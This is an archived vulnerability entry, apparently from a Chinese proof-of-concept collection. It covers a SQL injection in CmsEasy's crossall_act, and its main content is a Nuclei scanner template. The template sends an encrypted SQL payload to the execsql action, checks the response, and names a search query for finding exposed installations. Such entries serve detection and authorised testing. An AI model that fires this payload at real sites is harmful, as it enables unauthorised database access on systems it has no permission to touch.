---
title: 'cmseasy-crossall-sqli: CmsEasy crossall_act - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: cmseasy
product: CmsEasy crossall_act
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/cmseasy-crossall-act-sqli.yaml
biupoc_url: https://poc.biu.life/ti/P8cTHsRqGfMi_PW-0xZ2iaAmrkD2LzT4FejOxaMgW2HAFuGo4tRqH5tH3kp5fsYH_WWv07C0anaYnPTTxqAv7EbnurczGoLtHeI8
references:
- https://s4e.io/tools/cmseasy-crossall-act-sql-injection-scanner
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/CmsEasy-crossall_act.php-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/m0_68533808/article/details/141114490
- https://www.ctfiot.com/100700.html
- https://zhuanlan.zhihu.com/p/697349591
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# cmseasy-crossall-sqli: CmsEasy crossall_act - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/P8cTHsRqGfMi_PW-0xZ2iaAmrkD2LzT4FejOxaMgW2HAFuGo4tRqH5tH3kp5fsYH_WWv07C0anaYnPTTxqAv7EbnurczGoLtHeI8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：CmsEasy crossall_act
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

CmsEasy crossall_act.php SQL Injection Vulnerability. CmsEasy has a SQL injection vulnerability. Any SQL command can be executed by encrypting the SQL statement in the file service.php.

## PoC

```yaml
id: cmseasy-crossall-sqli

info:
  name: CmsEasy crossall_act - SQL Injection
  author: SleepingBag945
  severity: high
  description: |
    CmsEasy crossall_act.php SQL Injection Vulnerability. CmsEasy has a SQL injection vulnerability. Any SQL command can be executed by encrypting the SQL statement in the file service.php.
  reference:
    - https://cn-sec.com/archives/1580677.html
    - https://github.com/GREENHAT7/pxplan/blob/e2fc04893ca95e177021ddf61cc2134ecc120a8e/goby_pocs/CmsEasy_crossall_act.php_SQL_injection_vulnerability.json#L28
  classification:
    cpe: cpe:2.3:a:cmseasy:cmseasy:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: cmseasy
    product: cmseasy
    fofa-query: app="CmsEasy"
  tags: cmseasy,sqli,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?case=crossall&act=execsql&sql=WY8gzSfZwW9R5YvyK"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{"123":"123"}'

      - type: status
        status:
          - 200
# digest: 490a0046304402202aac0ab27692820979e304f68701c6778dd30b3e2d66f40c5a5d7ddd3228ccc70220315cb948bee360543aac415fd4a7d95fe4323c882324b32cf634cbee9b66bd45:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cmseasy-crossall-sqli-cmseasy-crossall-act-sql-injection.yaml`](../../pocs/2025/2025_cmseasy-crossall-sqli-cmseasy-crossall-act-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/cmseasy-crossall-act-sqli.yaml
- https://s4e.io/tools/cmseasy-crossall-act-sql-injection-scanner
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/CmsEasy-crossall_act.php-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/m0_68533808/article/details/141114490
- https://www.ctfiot.com/100700.html
- https://zhuanlan.zhihu.com/p/697349591
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
